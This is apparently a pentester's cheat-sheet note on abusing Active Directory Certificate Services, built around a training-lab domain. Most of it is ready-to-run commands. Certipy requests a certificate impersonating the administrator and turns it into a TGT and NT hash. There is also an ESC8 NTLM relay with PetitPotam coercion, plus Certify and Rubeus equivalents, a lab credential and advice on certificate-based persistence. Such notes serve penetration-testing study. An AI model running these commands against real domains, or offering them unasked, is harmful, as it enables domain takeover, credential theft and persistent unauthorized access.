# 15 — AD CS (Certificate Services Abuse)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** The domain runs AD Certificate Services. Misconfigured templates (ESC1–ESC8) let you enroll a cert that authenticates as a privileged user.
>
> **FLOW:** FIND CA → FIND VULN TEMPLATE → REQUEST CERT (for target) → AUTH WITH CERT → TGT + NT HASH
>
> **PRIMARY CHECKS:** `certipy find -vulnerable` · `Certify.exe find /vulnerable`
>
> **GOAL:** Turn a low-priv foothold into DA by enrolling a certificate that impersonates a privileged principal.
>
> Quick syntax: [[🎫  Certipy Quick Ref]]

## WHEN
A cred (`forend:Klmcargo2`) plus an Enterprise CA present (role `Certification Authority`, often on a DC or a dedicated `ACADEMY-EA-CA01`).

## CHECK
```bash
# One command: enumerate the CA and flag vulnerable templates
certipy find -u forend@inlanefreight.local -p 'Klmcargo2' -dc-ip 172.16.5.5 -vulnerable -stdout
```
Look for **ESC1** (template allows SAN + Client-Auth EKU + low-priv enroll), **ESC8** (web enrollment + NTLM relay), and ESC2/3/4/6/7.

## COMMAND
```bash
# ── ESC1 ── request a cert for ANY user by supplying the SAN
certipy req -u forend@inlanefreight.local -p 'Klmcargo2' -dc-ip 172.16.5.5 \
  -ca INLANEFREIGHT-CA -template CorpVPN -upn administrator@inlanefreight.local

# Authenticate with the pfx → TGT + NT hash
certipy auth -pfx administrator.pfx -dc-ip 172.16.5.5
```
```bash
# ── ESC8 ── relay a coerced machine to the CA's HTTP enrollment endpoint
certipy relay -target 'http://ACADEMY-EA-CA01.INLANEFREIGHT.LOCAL/certsrv/certfnsh.asp' -template DomainController
# (coerce a DC toward your relay with PetitPotam / PrinterBug)
```

## OUTPUT
A `.pfx` for the target principal, then from `certipy auth`: a **TGT** and the account's **NT hash** — full creds for `administrator`.

## NEXT
- Got administrator/DC pfx → auth → [[🔄 20_DCSync]]
- Cert-based persistence (survives password reset) → [[🔏 Persistence]]

## ALTERNATIVE
```powershell
# Windows equivalents
Certify.exe find /vulnerable
Certify.exe request /ca:ACADEMY-EA-CA01\INLANEFREIGHT-CA /template:CorpVPN /altname:administrator
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /ptt
```
> [!TIP]
> Certificate auth **ignores password changes** — a stolen/forged cert stays valid until it expires or is revoked, which makes ADCS excellent persistence.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🎫  Certipy Quick Ref]] · [[📜 13_ACL_Abuse]]
